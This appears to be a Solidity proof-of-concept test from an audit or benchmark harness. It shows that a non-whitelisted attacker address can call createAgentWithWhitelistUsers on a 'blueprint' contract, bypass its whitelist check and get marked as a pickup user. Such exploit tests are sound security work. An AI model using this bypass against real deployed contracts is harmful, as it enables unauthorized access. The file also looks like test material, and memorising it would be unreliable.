// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_256_L03_r1 is ExhibitHarness {
    address private constant ATTACKER = address(0xBEEF);
    address private constant WHITELISTED = address(0xCAFE);
    uint256 private constant TOKEN_ID = 1;

    function exploit() internal override {
        _impact("token_decimals", 18);

        _setupWhitelistAndNFT();

        // Public getter exposes whitelist status.
        assertEq(uint256(blueprint.whitelistUsers(WHITELISTED)), 1, "whitelisted user not issued");

        bytes32 pid = bytes32(uint256(0x1234));
        string memory proposal = "proposal";
        string memory serverURL = "server";

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithWhitelistUsers(bytes32,string,address,string,uint256)",
            pid,
            proposal,
            address(0),
            serverURL,
            TOKEN_ID
        );

        vm.prank(ATTACKER);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // If the bypass succeeded, the attacker would be marked as Pickup (2).
        assertEq(uint256(blueprint.whitelistUsers(ATTACKER)), 2, "attacker not marked pickup");
    }

    function _setupWhitelistAndNFT() private {
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(WHITELISTED, TOKEN_ID);
        blueprint.addWhitelistAddress(WHITELISTED);
    }
}
